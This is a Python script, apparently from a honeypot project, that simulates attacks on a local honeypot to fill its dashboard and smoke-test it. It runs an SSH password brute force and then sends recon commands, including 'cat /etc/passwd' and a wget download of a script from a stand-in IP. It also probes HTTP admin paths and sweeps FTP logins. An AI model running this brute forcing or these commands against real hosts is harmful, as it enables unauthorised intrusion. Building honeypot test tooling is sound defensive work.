#!/usr/bin/env python3
"""Drive realistic-looking attacks against a running honeypot.

Generates an SSH credential brute force (with post-login recon commands once a
login is accepted), HTTP admin-panel probes and a form login, and an FTP login
sweep. Useful for populating the dashboard for a demo/screenshot and for a quick
end-to-end smoke test. Point it at a honeypot started with the default ports:

    python honeypot.py                 # terminal 1
    python samples/simulate_attacks.py # terminal 2
"""

from __future__ import annotations

import argparse
import asyncio

import asyncssh

USERNAMES = ["root", "admin", "user", "oracle", "postgres"]
PASSWORDS = ["123456", "password", "admin", "root", "toor", "letmein"]
RECON_COMMANDS = [
    "whoami",
    "uname -a",
    "cat /etc/passwd",
    "wget http://198.51.100.7/x.sh",
    "ps aux",
]
HTTP_PROBES = ["/", "/admin", "/.env", "/wp-login.php", "/phpmyadmin"]


async def attack_ssh(host: str, port: int) -> None:
    for user in USERNAMES:
        for pw in PASSWORDS:
            try:
                async with asyncssh.connect(
                    host,
                    port,
                    username=user,
                    password=pw,
                    known_hosts=None,
                    client_keys=None,
                    connect_timeout=5,
                ) as conn:
                    for cmd in RECON_COMMANDS:
                        try:
                            await conn.run(cmd, check=False, timeout=5)
                        except Exception:
                            break
            except (asyncssh.Error, OSError):
                pass
    print("ssh: done")


async def attack_http(host: str, port: int) -> None:
    for path in HTTP_PROBES:
        await _http_request(
            host, port, f"GET {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: sqlmap/1.7\r\n\r\n"
        )
    for user, pw in (("admin", "admin"), ("root", "toor")):
        body = f"username={user}&password={pw}"
        await _http_request(
            host,
            port,
            "POST /login HTTP/1.1\r\nHost: " + host + "\r\n"
            "Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: {len(body)}\r\n\r\n{body}",
        )
    print("http: done")


async def _http_request(host: str, port: int, raw: str) -> None:
    try:
        reader, writer = await asyncio.open_connection(host, port)
        writer.write(raw.encode("latin-1"))
        await writer.drain()
        await reader.read()
        writer.close()
        await writer.wait_closed()
    except OSError:
        pass


async def attack_ftp(host: str, port: int) -> None:
    for user in USERNAMES:
        for pw in PASSWORDS[:3]:
            await _ftp_login(host, port, user, pw)
    print("ftp: done")


async def _ftp_login(host: str, port: int, user: str, pw: str) -> None:
    try:
        reader, writer = await asyncio.open_connection(host, port)
        await reader.readline()
        for line in (f"USER {user}\r\n", f"PASS {pw}\r\n", "QUIT\r\n"):
            writer.write(line.encode("latin-1"))
            await writer.drain()
            await reader.readline()
        writer.close()
        await writer.wait_closed()
    except OSError:
        pass


async def main_async(args: argparse.Namespace) -> None:
    tasks = []
    if args.ssh:
        tasks.append(attack_ssh(args.host, args.ssh))
    if args.http:
        tasks.append(attack_http(args.host, args.http))
    if args.ftp:
        tasks.append(attack_ftp(args.host, args.ftp))
    await asyncio.gather(*tasks)


def main() -> int:
    parser = argparse.ArgumentParser(description="Simulate attacks on a honeypot.")
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--ssh", type=int, default=2222, help="0 to skip")
    parser.add_argument("--http", type=int, default=8080, help="0 to skip")
    parser.add_argument("--ftp", type=int, default=2121, help="0 to skip")
    args = parser.parse_args()
    asyncio.run(main_async(args))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
